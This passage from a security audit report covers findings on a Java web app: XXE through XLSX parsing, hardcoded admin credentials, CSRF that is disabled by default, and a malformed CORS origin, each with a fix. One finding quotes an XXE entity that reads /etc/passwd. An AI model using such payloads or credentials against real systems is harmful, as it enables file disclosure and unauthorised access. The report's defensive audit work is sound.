- **Explanation**: The endpoint parses a user-supplied XLSX file with `XSSFWorkbook` without disabling external entity resolution. With vulnerable POI versions (≤3.10, per the file's own comment), an attacker crafts an XLSX whose embedded XML (e.g., `[Content_Types].xml`) contains an external entity declaration. During parsing, the XML parser resolves the entity, enabling file disclosure (reading local files via `file://` URIs), SSRF (internal `http://` requests), or DoS (billion laughs). Since the parsed cell values are returned in the response, exfiltrated file contents can be retrieved directly. Fix: upgrade poi-ooxml to ≥3.15 or explicitly disable DTDs/external entities on the underlying XML parser.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE via malicious xlsx file parsed by xlsx-streamer
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: The endpoint parses a user-supplied xlsx file with xlsx-streamer (< 2.1.0), which parses the embedded XML (e.g., `xl/workbook.xml`) with an XML parser that does not disable external entities. An attacker uploads a crafted xlsx containing an external entity (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or an HTTP URL) to read arbitrary local files or perform SSRF. Fix: upgrade xlsx-streamer to 2.1.0+ or configure a hardened XML parser.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded plaintext credentials in in-memory authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:112-114`
- **CWE**: CWE-798
- **Evidence**:
```java
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Usernames and passwords are hardcoded in source with no `PasswordEncoder`. Anyone with access to the source or the compiled artifact obtains valid credentials, and the `admin` account holds the `ADMIN` role. Passwords are also stored/compared in plaintext. Use `BCryptPasswordEncoder` and externalize credentials.

### [MEDIUM] CSRF protection disabled by default and only applied to configured methods
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-32, 53-56`
- **CWE**: CWE-352
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
return allowedMethods.contains(request.getMethod());
```
- **Explanation**: The matcher returns `false` (no CSRF check) unless `joychou.security.csrf.enabled` is explicitly enabled, and even when enabled, only methods listed in `csrfMethod` are protected. If the property is missing/misconfigured or a state-changing method (e.g., `PUT`, `DELETE`) is omitted, cross-site request forgery attacks against authenticated sessions succeed. Additionally, the large `csrfExcludeUrl` exclusion list can silently disable protection on sensitive endpoints.

### [LOW] Misconfigured CORS allowed origin (scheme-less origin)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97`
- **CWE**: CWE-942
- **Evidence**:
```java
allowOrigins.add("joychou.org");
```
- **Explanation**: `joychou.org` is not a valid origin (missing scheme), so it will never match a browser `Origin` header. If a developer "fixes" this by using a wildcard or `setAllowedOriginPatterns` with credentials enabled, it becomes an exploitable cross-origin data theft vector. The intended origin should be `https://joychou.org`.

## src/main/resources/logback-online.xml

_No vulnerabilities found._
